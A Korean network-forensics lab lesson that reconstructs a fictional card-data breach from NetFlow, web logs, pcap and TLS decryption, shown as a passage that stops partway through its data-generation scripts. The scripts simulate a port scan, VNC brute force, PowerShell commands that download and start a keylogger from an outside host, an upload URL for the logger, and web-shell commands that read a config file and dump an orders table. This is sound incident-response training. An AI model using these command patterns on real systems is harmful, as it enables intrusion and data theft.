---
title: "5.12강 — 종합 실습: NetFlow·웹 로그·pcap·TLS 복호화로 사건 재구성"
tags:
  - training
  - network-forensics
  - lab
  - incident-response
---

# 5.12강 — 종합 실습: NetFlow·웹 로그·pcap·TLS 복호화로 사건 재구성 { #lab-comprehensive }

!!! abstract "이번 회차의 범위"
    - 여러 증거(**NetFlow, 웹 서버 로그, 전체 패킷 캡처, 서버 개인키**)를 오가며 하나의 사건을 처음부터 끝까지 재구성하기
    - 증거마다 **잘 보이는 것과 안 보이는 것**을 알고, 언제 어떤 증거로 넘어갈지 정하기
    - NetFlow로 전체 그림 잡기 → 웹 로그로 요청 확인 → pcap에서 필요한 부분만 잘라 내기 → TLS 복호화로 암호화된 내용 보기
    - 포트 스캔, 무차별 대입, 원격 데스크톱 조작, 키로거 업로드, 웹셸 명령, 데이터 유출의 흔적 읽기
    - 찾은 것을 **타임라인**으로 모으고, 새로 알게 될 때마다 고쳐 가기

!!! note "실습 환경과 표기"
    증거 세트는 이 페이지의 스크립트로 만들었어요. 웹 서버로 가는 **HTTPS 세션은 진짜**예요. 파이썬으로 만든 실습용 웹 서버(TLS 1.2)에 curl로 요청을 실제로 보내 캡처하고, 시각과 MAC 주소만 사건 시나리오에 맞게 옮겼어요. 그래서 실행할 때마다 암호문과 해시가 달라져요. 나머지(스캔, VNC, HTTP 내려받기, 키로거 업로드, DNS)는 파이썬 pcap 작성기로 만든 **훈련용 데이터**&#8203;예요. 내려받은 "도구"는 앞부분만 형식을 흉내 낸 가짜이고, 유출된 주문 자료의 이름·메일은 가상이며 카드 번호는 결제 업계가 **공개한 테스트 번호**&#8203;만 썼어요. 분석은 nfdump 1.7.3, tcpdump, mergecap, tshark 4.2.2, 파이썬 3.13으로 했고 **(직접 실행 결과)**&#8203;는 2026-12-14(KST)에 얻었어요. 분석 중 시각은 모두 **UTC**&#8203;로 맞췄어요(`TZ=UTC`). 사례는 **(가상 사례)**&#8203;예요.

## 1. 상황 { #situation }

**(가상 사례)** 친구 윤혜진 님은 도자기 공방 "한결공방"을 운영해요. 예전에 온라인 가게를 몇 번 열었다 닫으면서 고객 주문 자료가 꽤 쌓였고, 지금은 새 가게 `shop.hangyeol.example`을 준비하고 있어요. 도메인과 인터넷 회선은 마련했지만 **아직 공개하지 않았어요.** 검색 엔진에도 안 나오고, 아는 사람 몇 명에게만 주소를 알려 줬어요.

그런데 카드사 보안 담당자에게서 연락이 왔어요. **한결공방이 카드 정보 유출의 출처로 보인다**는 거예요. 혜진 님은 영문을 모르겠다고 해요. 지금 운영 중인 가게가 없으니까요. 카드사가 알려 준 정보는 이것뿐이에요.

| 항목 | 값 |
| --- | --- |
| 상대 IP | `192.0.2.201` |
| 상대 TCP 포트 | `50412` |
| 대략의 시각 | 2026-11-25 13:40 UTC (한국 시간 22:40) |

다행히 예전에 해 준 조언을 혜진 님이 따랐어요. 작은 가게치고는 꼼꼼한 게이트웨이(방화벽 겸 공유기)를 두었고, 이 장비가 **NetFlow**&#8203;를 남기고, 사무실 쪽 인터페이스의 **전체 패킷**&#8203;을 2 MB 단위로 돌려 가며 저장해요(실습용으로 작게 잡았어요).

| 장비 | 주소 | 설명 |
| --- | --- | --- |
| 게이트웨이 | 바깥 `203.0.113.20`(eth0), 안쪽 `10.20.0.1`(eth1) | NAT. 들어오는 연결은 웹 서버용 80·443만 허용. **관리자 암호는 혜진 님도 알고 있음** |
| 웹 서버 `shop01` | `10.20.0.10` | 리눅스, 자체 쇼핑몰 프로그램. 모든 요청을 HTTPS로 넘김. `/admin`은 **사무실 내부 주소에서만** 접속 가능하게 막아 둠 |
| 관리용 PC `POS-ADMIN` | `10.20.0.42` | 윈도우. 계산대 겸 관리용 |

수집한 증거는 이래요.

**(직접 실행 결과)**

```text
$ find gw web -type f | sed 's|/nfcapd\.[0-9]*$|/nfcapd.*|' | sort | uniq -c
     59 gw/netflow/eth0/nfcapd.*
     59 gw/netflow/eth1/nfcapd.*
      1 gw/pcaps/eth1_20261124.pcap
      1 gw/pcaps/eth1_20261124.pcap1
      1 gw/pcaps/eth1_20261124.pcap2
      1 web/etc/tls/shop.hangyeol.example.key
      1 web/logs/ssl_access_log
      1 web/logs/ssl_request_log
$ md5sum gw/pcaps/* web/logs/*
8c7175f39c49a9ffc8811643270bbaff  gw/pcaps/eth1_20261124.pcap
ef45ee321cd4737a3a34f982fc242af5  gw/pcaps/eth1_20261124.pcap1
a37e0d8eb95120385d7250c0261f168b  gw/pcaps/eth1_20261124.pcap2
1e1088a2e88525bdf6f94fbb8035d4a7  web/logs/ssl_access_log
7415334e5295cd0d5d33f63eee011fa6  web/logs/ssl_request_log
```

- `gw/netflow/eth0`, `eth1`: 게이트웨이의 바깥·안쪽 인터페이스에서 만든 NetFlow. 같은 연결이 **양쪽에 한 번씩** 기록돼요.
- `gw/pcaps/`: 안쪽 인터페이스(eth1) 전체 패킷. 2 MB마다 다음 파일로 넘어가요(`.pcap`, `.pcap1`, `.pcap2`).
- `web/logs/`: 웹 서버의 HTTPS 접근 로그. `ssl_access_log`는 기본 접근 기록, `ssl_request_log`는 TLS 버전과 암호 스위트를 더 남겨요. **User-Agent와 Referer는 남기지 않아요.** 웹 서버 시계는 한국 시간(+0900)이에요.
- `web/etc/tls/`: 웹 서버의 **TLS 개인키**. 혜진 님이 서버에서 복사해 줬어요.

!!! tip "타임라인을 따로 적으면서 가요"
    찾은 사건마다 **시각(UTC), 내용, 출처(어떤 증거)**&#8203;를 표에 적어 두세요. 스프레드시트를 쓰면 새로 알게 된 사건을 끼워 넣고 다시 정렬하기 쉬워요. 타임라인은 시간 순서대로 **만들어지지 않아요.** 찾는 순서대로 쌓이고, 계속 다시 정렬돼요. 이 강의 마지막(9절)에 완성본이 있어요.

??? example "증거 세트 만들기 — mk512.sh와 스크립트(펼쳐 보기)"
    전체 순서예요. 실습용 웹 서버를 루프백 별칭 주소에 띄워 HTTPS 세션을 실제로 캡처하고(`cap512.sh`), 그 세션을 사건 시각으로 옮기고(`rewrite512.py`), 나머지 트래픽을 만들어(`synth512.py`) 합친 뒤, 안쪽 캡처에서 NAT 바깥쪽 모습을 만들어(`nat512.py`) 양쪽에서 NetFlow를 뽑아요. root 권한과 tcpdump, nfdump, curl이 필요해요.

    ```bash
    #!/bin/sh
    # Lesson 5.12: build the whole evidence set under lab/
    cd "$(dirname "$0")"
    sh scripts/cap512.sh > raw/drive.log
    python3 scripts/plan512.py > /dev/null
    rm -rf lab && mkdir -p lab/gw/pcaps lab/gw/netflow/eth0 lab/gw/netflow/eth1 lab/web/logs lab/web/etc/tls
    python3 scripts/rewrite512.py raw/tls.pcap raw/plan.json raw/windows.json raw/in-tls.pcap lab/web/logs
    python3 scripts/synth512.py raw/in-synth.u.pcap raw/out-only.u.pcap
    reordercap raw/in-synth.u.pcap raw/in-synth.pcap >/dev/null; reordercap raw/out-only.u.pcap raw/out-only.pcap >/dev/null
    mergecap -F pcap -w raw/inside.pcap raw/in-synth.pcap raw/in-tls.pcap
    python3 scripts/nat512.py raw/inside.pcap raw/out-nat.pcap
    mergecap -F pcap -w raw/outside.pcap raw/out-nat.pcap raw/out-only.pcap
    # the gateway rotated its LAN-side capture every 2 MB
    tcpdump -Z root -r raw/inside.pcap -w lab/gw/pcaps/eth1_20261124.pcap -C 2 2>/dev/null
    nfpcapd -r raw/outside.pcap -w lab/gw/netflow/eth0 -I eth0 >/dev/null 2>&1
    nfpcapd -r raw/inside.pcap -w lab/gw/netflow/eth1 -I eth1 >/dev/null 2>&1
    cp pki/shop.key lab/web/etc/tls/shop.hangyeol.example.key
    chmod -R a-w lab
    ```

    ```bash
    #!/bin/sh
    # Lesson 5.12: run the shop server on a loopback alias, record port 443, replay the planned HTTPS sessions.
    cd "$(dirname "$0")/.."
    unset http_proxy https_proxy HTTP_PROXY HTTPS_PROXY all_proxy ALL_PROXY no_proxy NO_PROXY
    ip link set lo mtu 1500; ethtool -K lo tso off gso off gro off >/dev/null 2>&1
    for a in 10.20.0.10 10.20.0.42 192.0.2.201 198.51.100.30; do ip addr add $a/32 dev lo 2>/dev/null; done
    while ss -tan state time-wait | grep -q '10.20.0.10:443'; do sleep 2; done   # fixed client ports: wait out TIME_WAIT
    rm -f raw/ssl_*.raw raw/tls.pcap
    TZ=Asia/Seoul python3 scripts/srv512.py pki/shop.key pki/shop.crt raw > raw/srv.log 2>&1 & S=$!
    while ! ss -ltn | grep -q '10.20.0.10:443'; do sleep 0.5; done
    tcpdump -q -i lo -s 0 -w raw/tls.pcap 'tcp and host 10.20.0.10 and port 443' 2>/dev/null & T=$!
    sleep 1
    python3 scripts/drive512.py raw/plan.json raw/windows.json
    sleep 1; kill $T; sleep 1; kill $S
    ```

    ```python
    """The planned HTTPS sessions (scenario times in UTC). Usage: plan512.py > plan.json"""
    import json, datetime
    def T(d, hms):
        h, m, s = hms.split(':')
        return datetime.datetime(2026, 11, d, int(h), int(m), 0, tzinfo=datetime.timezone.utc).timestamp() + float(s)
    P = []
    def add(d, hms, ip, port, path, ua, **kw): P.append(dict(t=T(d, hms), ip=ip, port=port, path=path, ua=ua, **kw))
    # day 1: a friend checks the unlisted site; the owner logs in to the admin pages from the office PC
    add(24, '00:41:07.2', '198.51.100.30', 52311, '/', 'chrome')
    add(24, '00:41:39.8', '198.51.100.30', 52314, '/', 'chrome')
    add(24, '07:31:12.4', '10.20.0.42', 50121, '/admin/login', 'edge')
    add(24, '07:31:40.1', '10.20.0.42', 50124, '/admin/login', 'edge', data='user=hjyoon&pass=Gyeol%21Clay2026')
    add(24, '07:31:40.6', '10.20.0.42', 50125, '/admin/', 'edge', cookie=1)
    # day 2: someone at the office PC (over VNC) logs in and uploads a plugin
    add(25, '04:09:31.0', '10.20.0.42', 50388, '/admin/login', 'edge')
    add(25, '04:09:58.3', '10.20.0.42', 50391, '/admin/login', 'edge', data='user=hjyoon&pass=Gyeol%21Clay2026')
    add(25, '04:09:58.9', '10.20.0.42', 50392, '/admin/', 'edge', cookie=1)
    add(25, '04:10:44.5', '10.20.0.42', 50396, '/admin/plugins', 'edge', cookie=1)
    add(25, '04:11:52.0', '10.20.0.42', 50399, '/admin/plugins/upload', 'edge', cookie=1, upload=1)
    add(25, '04:11:52.6', '10.20.0.42', 50400, '/admin/plugins?activated=gallery-lite', 'edge', cookie=1)
    add(25, '04:12:30.2', '10.20.0.42', 50403, '/content/plugins/gallery-lite/cache.php', 'edge')
    # day 2 evening: the web shell is used from outside
    add(25, '13:12:04.7', '192.0.2.201', 50311, '/content/plugins/gallery-lite/cache.php', 'chrome')
    add(25, '13:12:31.0', '192.0.2.201', 50318, '/content/plugins/gallery-lite/cache.php', 'chrome')
    cmds = [('13:14:02.4', 'sys', 'id'), ('13:14:40.9', 'sys', 'uname -a'), ('13:15:13.3', 'sys', 'pwd'),
            ('13:16:21.8', 'sys', 'ls -la ../../..'), ('13:18:05.1', 'read', '../../../config.php'),
            ('13:23:47.6', 'sql', 'SHOW TABLES'), ('13:25:10.2', 'sql', 'SELECT COUNT(*) FROM orders')]
    for k, (hms, a, c) in enumerate(cmds):
        add(25, hms, '192.0.2.201', 50340 + k * 7, '/content/plugins/gallery-lite/cache.php', 'tool', rsa=1,
            data=f"a={a}&c={c.replace(' ', '+').replace('*', '%2A').replace('(', '%28').replace(')', '%29')}")
    add(25, '13:41:26.3', '192.0.2.201', 50412, '/content/plugins/gallery-lite/cache.php', 'tool', rsa=1, data='a=dump&c=orders', rate='160k')
    add(25, '13:44:51.9', '192.0.2.201', 50419, '/content/plugins/gallery-lite/cache.php', 'tool', rsa=1, data='a=sys&c=id')
    print(json.dumps(P, indent=1))
    ```

    ```python
    """Lesson 5.12 lab web server: shop.hangyeol.example on 10.20.0.10:443 (TLS 1.2 only).
    Accepts ECDHE and, for "legacy clients", plain RSA key exchange (AES128-SHA): the misconfiguration
    that later lets us decrypt some sessions with the server key. Writes Apache-style logs with the
    client port appended so the times can be moved to the scenario later. Training data only."""
    import gzip, http.server, io, json, random, ssl, sys, time, urllib.parse

    KEY, CRT, LOGDIR = sys.argv[1], sys.argv[2], sys.argv[3]
    random.seed(512)
    FIRST = ['Minjun', 'Seoyeon', 'Jiho', 'Hayoon', 'Doyun', 'Jiwoo', 'Eunwoo', 'Sua', 'Siwoo', 'Jia', 'Ian', 'Ruby',
             'Oliver', 'Chloe', 'Lachlan', 'Isla', 'Noah', 'Mia', 'Hamish', 'Zara']
    LAST = ['Kim', 'Lee', 'Park', 'Choi', 'Jung', 'Kang', 'Yoon', 'Jang', 'Lim', 'Han', 'Smith', 'Nguyen', 'Brown', 'Wilson']
    TEST_PANS = ['4111111111111111', '4012888888881881', '5555555555554444', '5105105105105100', '378282246310005',
                 '4000056655665556', '2223003122003222', '6011111111111117']           # published test numbers only
    rows = []
    for i in range(1, 30001):
        f, l = random.choice(FIRST), random.choice(LAST)
        rows.append(f"({i},'{f} {l}','{f.lower()}.{l.lower()}{random.randint(1, 999)}@mail.example',"
                    f"'{random.choice(TEST_PANS)}','{random.randint(1, 12):02d}/{random.randint(27, 31)}',"
                    f"{random.randint(18, 420) * 1000},'2025-{random.randint(1, 12):02d}-{random.randint(1, 28):02d}')")
    DUMP = ("-- lab dump: fake customers, published test card numbers\nCREATE TABLE `orders` (`id` int, `name` varchar(64), "
            "`email` varchar(96), `card_no` varchar(19), `card_exp` varchar(5), `amount_krw` int, `ordered` date);\n"
            "INSERT INTO `orders` VALUES\n" + ",\n".join(rows) + ";\n").encode()
    DUMP_GZ = gzip.compress(DUMP, mtime=0)
    CONFIG = b"<?php\n// shop config\n$db_host = 'localhost';\n$db_user = 'shopapp';\n$db_pass = 'Kiln-7731-glaze';\n$db_name = 'hangyeol_shop';\n"

    def page(title, body): return f'<!doctype html><html><head><title>{title}</title></head><body>{body}</body></html>'.encode()
    SHELL_FORM = page('cache', '<form method=post><input name=a><input name=c><input type=submit></form>' + ' ' * 2048)

    class H(http.server.BaseHTTPRequestHandler):
        protocol_version = 'HTTP/1.1'
        server_version = 'Apache'
        sys_version = ''
        def log_message(self, *a): pass
        def version_string(self): return 'Apache'
        def date_time_string(self, timestamp=None):
            # the replay runs today; the Date header should show the scenario clock (raw/now.json from the driver)
            n = json.load(open(f'{LOGDIR}/now.json'))
            return super().date_time_string(n['t'] + (time.time() - n['real']))
        def send(self, code, body, ctype='text/html; charset=UTF-8', extra=()):
            self.send_response(code)
            self.send_header('Content-Type', ctype); self.send_header('Content-Length', str(len(body)))
            for k, v in extra: self.send_header(k, v)
            self.end_headers(); self.wfile.write(body)
            t = time.time(); host, port = self.client_address
            req = self.requestline
            z = time.strftime('%d/%b/%Y:%H:%M:%S +0900', time.localtime(t))
            with open(f'{LOGDIR}/ssl_access_log.raw', 'a') as f:
                f.write(f'{t:.6f} {port} {host} - - [{z}] "{req}" {code} {len(body) or "-"}\n')
            c = self.request.cipher()
            with open(f'{LOGDIR}/ssl_request_log.raw', 'a') as f:
                f.write(f'{t:.6f} {port} [{z}] {host} {self.request.version()} {c[0]} "{req}" {len(body) or "-"}\n')
        def do_GET(self):
            p = urllib.parse.urlsplit(self.path).path
            if p == '/': return self.send(200, page('Hangyeol Studio', '<h1>Hangyeol Studio</h1><p>Opening soon.</p>' + 'x' * 6000))
            if p == '/admin/login': return self.send(200, page('Log in', '<form method=post><input name=user><input name=pass type=password></form>'))
            if p.startswith('/admin'): return self.send(200, page('Admin', '<h1>Dashboard</h1>' + 'y' * 18000))
            if p == '/content/plugins/gallery-lite/cache.php': return self.send(200, SHELL_FORM)
            return self.send(404, page('404', 'Not found'))
        def do_POST(self):
            n = int(self.headers.get('Content-Length', 0)); body = self.rfile.read(n)
            p = urllib.parse.urlsplit(self.path).path
            if p == '/admin/login': return self.send(302, b'', extra=[('Location', '/admin/'), ('Set-Cookie', 'shop_admin=9f1c2e7a; Secure; HttpOnly')])
            if p == '/admin/plugins/upload': return self.send(302, b'', extra=[('Location', '/admin/plugins?activated=gallery-lite')])
            if p == '/content/plugins/gallery-lite/cache.php':
                q = urllib.parse.parse_qs(body.decode())
                a, c = q.get('a', [''])[0], q.get('c', [''])[0]
                if a == 'sys':
                    out = {'id': 'uid=48(apache) gid=48(apache) groups=48(apache)',
                           'uname -a': 'Linux shop01 5.14.0-503.el9.x86_64 #1 SMP x86_64 GNU/Linux',
                           'pwd': '/var/www/html/content/plugins/gallery-lite',
                           'ls -la ../../..': 'config.php\ncontent\nindex.php\nadmin\n'}.get(c, '')
                    return self.send(200, page('cache', '<pre>' + out + '</pre>' + ' ' * 1024))
                if a == 'read': return self.send(200, page('cache', '<pre>' + CONFIG.decode().replace('<', '&lt;') + '</pre>' + ' ' * 1024))
                if a == 'sql':
                    out = {'SHOW TABLES': 'customers\norders\nproducts\nsettings', 'SELECT COUNT(*) FROM orders': '30000'}.get(c, '')
                    return self.send(200, page('cache', '<pre>' + out + '</pre>' + ' ' * 1024))
                if a == 'dump':
                    return self.send(200, DUMP_GZ, ctype='application/octet-stream',
                                     extra=[('Content-Disposition', 'attachment; filename="orders.sql"'), ('Content-Encoding', 'gzip')])
                return self.send(200, SHELL_FORM)
            return self.send(404, page('404', 'Not found'))

    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
    ctx.maximum_version = ssl.TLSVersion.TLSv1_2
    ctx.set_ciphers('ECDHE-RSA-AES128-GCM-SHA256:AES128-SHA:@SECLEVEL=0')
    ctx.load_cert_chain(CRT, KEY)
    srv = http.server.ThreadingHTTPServer(('10.20.0.10', 443), H)
    srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
    import hashlib
    open(f'{LOGDIR}/dump.sha256', 'w').write(f'{hashlib.sha256(DUMP_GZ).hexdigest()} {len(DUMP_GZ)} gz\n{hashlib.sha256(DUMP).hexdigest()} {len(DUMP)} raw\n')
    srv.serve_forever()
    ```

    ```python
    """Replay the planned HTTPS sessions against srv512.py with curl, one TCP connection per request.
    Records the real start time of each session so rewrite512.py can move it to its scenario time.
    Usage: drive512.py plan.json windows.json"""
    import json, subprocess, sys, time, zipfile, io, os

    plan = json.load(open(sys.argv[1]))
    win = []
    UA = {'chrome': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36',
          'edge': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0',
          'tool': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'}
    # the uploaded "plugin": a harmless placeholder archive (no working web shell in this lab)
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, 'w', zipfile.ZIP_DEFLATED) as z:
        for name, text in [('gallery-lite/gallery-lite.php', '<?php /* Plugin Name: Gallery Lite 1.0.2 */\n' + '// gallery code\n' * 300),
                           ('gallery-lite/cache.php', '<?php /* lab placeholder: the real tool would be here */\n' + '// padding\n' * 120)]:
            zi = zipfile.ZipInfo(name, (2026, 11, 20, 9, 0, 0)); z.writestr(zi, text)
    open('/tmp/gallery-lite.zip', 'wb').write(buf.getvalue())

    for i, s in enumerate(plan):
        cmd = ['curl', '-sk', '--noproxy', '*', '--tlsv1.2', '--interface', s['ip'], '--local-port', str(s['port']),
               '--resolve', 'shop.hangyeol.example:443:10.20.0.10', '-A', UA[s['ua']], '-o', '/dev/null',
               '-w', '%{http_code} %{size_download} %{ssl_verify_result}\\n']
        if s.get('rsa'): cmd += ['--ciphers', 'AES128-SHA']
        if s.get('rate'): cmd += ['--limit-rate', s['rate']]
        if s.get('cookie'): cmd += ['-b', 'shop_admin=9f1c2e7a']
        if s.get('data') is not None: cmd += ['--data-raw', s['data']]
        if s.get('upload'): cmd += ['-F', 'plugin=@/tmp/gallery-lite.zip;type=application/zip']
        cmd.append('https://shop.hangyeol.example' + s['path'])
        json.dump({'t': s['t'], 'real': time.time()}, open('raw/now.json', 'w'))
        t0 = time.time()
        r = subprocess.run(cmd, capture_output=True, text=True)
        t1 = time.time()
        win.append({'i': i, 'ip': s['ip'], 'port': s['port'], 't0': t0, 't1': t1})
        print(f"{s['t']} {s['ip']}:{s['port']} {s['path'][:40]:40} -> {r.stdout.strip()} {r.stderr.strip()[:80]}")
        time.sleep(0.4)
    json.dump(win, open(sys.argv[2], 'w'), indent=1)
    ```

    ```python
    """Move each captured HTTPS session to its scenario time, give it LAN-side MAC addresses and TTLs,
    and turn the server's raw logs into Apache-style logs on the same clock.
    Usage: rewrite512.py raw/tls.pcap raw/plan.json raw/windows.json out.pcap LOGDIR"""
    import json, struct, sys, time, os
    raw, plan, win, out, logdir = sys.argv[1:6]
    plan = json.load(open(plan)); win = json.load(open(win))
    def csum(b):
        if len(b) % 2: b += b'\0'
        s = sum(struct.unpack('!%dH' % (len(b) // 2), b))
        while s >> 16: s = (s & 0xffff) + (s >> 16)
        return (~s) & 0xffff
    mac = lambda s: bytes.fromhex(s.replace(':', ''))
    GW_IN, WEB, PC = mac('00:0d:b9:4a:10:01'), mac('52:54:00:3a:00:10'), mac('3c:7c:3f:1e:42:42')
    sess = {(w['ip'], w['port']): (w, plan[w['i']]) for w in win}
    def shift(ip, port, ts):
        w, p = sess[(ip, port)]
        return p['t'] + (ts - w['t0'])

    f = open(raw, 'rb'); gh = f.read(24); pk = []
    while True:
        h = f.read(16)
        if len(h) < 16: break
        s, us, il, ol = struct.unpack('<IIII', h); d = bytearray(f.read(il)); ts = s + us / 1e6
        ihl = (d[14] & 15) * 4; tcp = 14 + ihl
        src = '.'.join(map(str, d[26:30])); dst = '.'.join(map(str, d[30:34]))
        sp, dp = struct.unpack('!HH', d[tcp:tcp + 4])
        to_srv = dp == 443
        cip, cport = (src, sp) if to_srv else (dst, dp)
        if (cip, cport) not in sess: continue
        nts = shift(cip, cport, ts)
        inside = cip.startswith('10.20.')
        cmac = PC if inside else GW_IN
        d[0:6], d[6:12] = (WEB, cmac) if to_srv else (cmac, WEB)
        d[22] = (128 if inside else 50) if to_srv else 64
        d[24:26] = b'\0\0'; d[24:26] = struct.pack('!H', csum(bytes(d[14:tcp])))
        pk.append((nts, bytes(d)))
    pk.sort(key=lambda x: x[0])
    o = open(out, 'wb'); o.write(gh)
    for ts, d in pk:
        s = int(ts); us = int(round((ts - s) * 1e6))
        if us == 1000000: s, us = s + 1, 0
        o.write(struct.pack('<IIII', s, us, len(d), len(d)) + d)
    os.environ['TZ'] = 'Asia/Seoul'; time.tzset()                   # the web server's clock is set to KST
    for name in ('ssl_access_log', 'ssl_request_log'):
        lines = []
        for line in open(f'{os.path.dirname(raw)}/{name}.raw'):
            ts, port, rest = line.split(' ', 2)
            host = rest.split(' ')[0] if name == 'ssl_access_log' else rest.split('] ', 1)[1].split(' ')[0]
            nts = shift(host, int(port), float(ts))
            z = time.strftime('%d/%b/%Y:%H:%M:%S +0900', time.localtime(nts))
            lines.append((nts, rest.split('[', 1)[0] + '[' + z + ']' + rest.split(']', 1)[1]))
        with open(f'{logdir}/{name}', 'w') as g:
            g.writelines(l for _, l in sorted(lines))
    print(len(pk), 'packets,', len(sess), 'sessions')
    ```

    ```python
    """Lesson 5.12 dataset, part 1 (deterministic, seed 512): everything except the HTTPS sessions.
    Writes the inside view (gateway's LAN side) and the probes that only the outside interface saw.
    Training data only: the "tools" are placeholders and random bytes. Usage: synth512.py inside.pcap outside-only.pcap"""
    import base64, datetime, random, struct, sys, zlib
    sys.path.insert(0, __file__.rsplit('/', 1)[0])
    from pcapw import Pcap, Session, udp, dns_msg

    random.seed(512)
    def T(d, hms):
        h, m, s = hms.split(':')
        return datetime.datetime(2026, 11, d, int(h), int(m), 0, tzinfo=datetime.timezone.utc).timestamp() + float(s)
    def rnd(n): return bytes(random.getrandbits(8) for _ in range(n))
    GW_IN, GW_OUT, ISP = '00:0d:b9:4a:10:01', '00:0d:b9:4a:10:02', '00:00:5e:00:01:01'
    WEB, PC = ('52:54:00:3a:00:10', '10.20.0.10'), ('3c:7c:3f:1e:42:42', '10.20.0.42')
    PUB, DNS = '203.0.113.20', '198.51.100.53'
    pin, pout = Pcap(sys.argv[1]), Pcap(sys.argv[2])
    ext = lambda ip, port, ttl=50: (GW_IN, ip, port, ttl)            # an outside host as seen on the LAN side

    # --- reconnaissance: a SYN sweep of the public address --------------------------------------
    SCANNER = '198.51.100.66'
    FWD = {80: WEB, 443: WEB, 5900: PC}                                # the gateway's port forwards
    ports = sorted(set([21, 22, 23, 25, 53, 80, 110, 111, 135, 139, 143, 443, 445, 993, 995, 1433, 1723, 3306, 3389,
                        5800, 5900, 5901, 8000, 8080, 8443] + random.sample(range(1, 10000), 175)))
    t = T(24, '02:10:04.1')
    for p in ports:
        sp = random.randint(40000, 65000)
        if p in FWD:
            mac, ip = FWD[p]
            s = Session(pin, t, ext(SCANNER, sp, 49), (mac, ip, p, 64 if ip == WEB[1] else 128), rtt=0.11)
            s._raw(s.c, s.s, s.cs, s.ss, 0x04)                         # scanner resets once the port answers
        else:                                                          # dropped at the gateway: outside view only
            pout.pkt(t, ISP, GW_OUT, SCANNER, PUB, sp, p, random.getrandbits(32), 0, 0x02, ttl=49)
        t += random.uniform(2.0, 5.0)

    # --- VNC ---------------------------------------------------------------------------------------
    def vnc_auth(s, ok):
        s.send(False, b'RFB 003.008\n'); s.send(True, b'RFB 003.008\n')
        s.send(False, b'\x01\x02'); s.send(True, b'\x02')
        s.send(False, rnd(16)); s.send(True, rnd(16))
        if ok: s.send(False, struct.pack('!I', 0))
        else:
            msg = b'Authentication failed'
            s.send(False, struct.pack('!II', 1, len(msg)) + msg)

    BRUTE = 'BRUTE'
    t, sp = T(24, '02:35:12.6'), 51020
    for i in range(641):
        s = Session(pin, t, ext(SCANNER, sp, 49), (PC[0], PC[1], 5900, 128), rtt=0.11)
        vnc_auth(s, ok=(i == 640)); s.close()
        t += random.uniform(13.5, 16.5); sp += random.choice((1, 1, 2))

    KEYSYM = {'\n': 0xff0d, '\t': 0xff09}
    def operator(start, end, typing, name=b'POS-ADMIN', cport=0):
        """An interactive session: screen updates from the PC, pointer and key events from the operator."""
        s = Session(pin, start, ext('192.0.2.77', cport, 47), (PC[0], PC[1], 5900, 128), rtt=0.09)
        vnc_auth(s, ok=True)
        s.send(True, b'\x01')
        pf = struct.pack('!BBBBHHHBBB3x', 32, 24, 0, 1, 255, 255, 255, 16, 8, 0)
        s.send(False, struct.pack('!HH', 1920, 1080) + pf + struct.pack('!I', len(name)) + name)
        s.send(True, struct.pack('!BxH', 2, 3) + struct.pack('!iii', 7, 0, -239))       # SetEncodings: Tight, Raw, cursor
        typing = sorted(typing)
        while s.t < end:
            s.send(True, struct.pack('!BBHHHH', 3, 1, 0, 0, 1920, 1080))                # incremental update request
            w, h = random.choice([(32, 16), (64, 16), (48, 32), (64, 24)])
            x, y = random.randint(0, 1800), random.randint(0, 1000)
            s.send(False, struct.pack('!BxH', 0, 1) + struct.pack('!HHHHi', x, y, w, h, 0) + rnd(w * h * 4), gap=0.0005)
            if random.random() < 0.3:
                s.send(True, struct.pack('!BBHH', 5, 0, random.randint(0, 1919), random.randint(0, 1079)))
            while typing and typing[0][0] <= s.t:
                _, text = typing.pop(0)
                for ch in text:
                    k = KEYSYM.get(ch, ord(ch))
                    s.send(True, struct.pack('!BBxxI', 4, 1, k)); s.wait(0.05)
                    s.send(True, struct.pack('!BBxxI', 4, 0, k)); s.wait(random.uniform(0.08, 0.22))
            s.wait(random.uniform(1.6, 2.4))
        s.close()
        return s

    def get(t, path, body, ua, ctype, host='203.0.113.150', cport=0, mac_ip=PC):
        s = Session(pin, t, (mac_ip[0], mac_ip[1], cport, 128), (GW_IN, host, 80, 52), rtt=0.16)
        s.send(True, (f'GET {path} HTTP/1.1\r\nUser-Agent: {ua}\r\nHost: {host}\r\nConnection: Keep-Alive\r\n\r\n').encode())
        s.send(False, (f'HTTP/1.1 200 OK\r\nServer: nginx\r\nContent-Type: {ctype}\r\nContent-Length: {len(body)}\r\n'
                       'Last-Modified: Thu, 20 Nov 2026 01:12:40 GMT\r\n\r\n').encode() + body)
        s.close()

    PS_UA = 'Mozilla/5.0 (Windows NT; Windows NT 10.0; ko-KR) WindowsPowerShell/5.1.26100.2161'
    EDGE = ('Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) '
            'Chrome/142.0.0.0 Safari/537.36 Edg/142.0.0.0')
    pe = (b'MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00\xff\xff\x00\x00' + b'\x00' * 44 + b'\x80\x00\x00\x00').ljust(0x80, b'\x00')
    pe += b'PE\x00\x00\x64\x86' + rnd(48640 - 0x86)                    # placeholder, not a working program
    cfg = (b'# kbm settings\nurl=http://logs.telemetry-sync.example/v1/up\nevery=1800\nmax=2048\n'
           b'titles=1\nlayout=ko-KR,en-US\n' + b'# ' + b'=' * 60 + b'\n') * 6

    # day 1, session 1: install the logger
    typed1 = [(T(24, '06:08:31'), 'powershell\n'),
              (T(24, '06:09:20'), 'iwr http://203.0.113.150/u/kbm.exe -OutFile $env:APPDATA\\kbm.exe\n'),
              (T(24, '06:10:02'), 'iwr http://203.0.113.150/u/kbm.dat -OutFile $env:APPDATA\\kbm.dat\n'),
              (T(24, '06:10:48'), 'start $env:APPDATA\\kbm.exe\n'), (T(24, '06:11:20'), 'exit\n')]
    operator(T(24, '06:02:10.4'), T(24, '06:16:31'), typed1, cport=49822)
    get(T(24, '06:09:36.4'), '/u/kbm.exe', pe, PS_UA, 'application/octet-stream', cport=50061)
    get(T(24, '06:10:17.9'), '/u/kbm.dat', cfg, PS_UA, 'application/octet-stream', cport=50063)

    # --- the logger's uploads ---------------------------------------------------------------------
    LOG = '198.51.100.88'
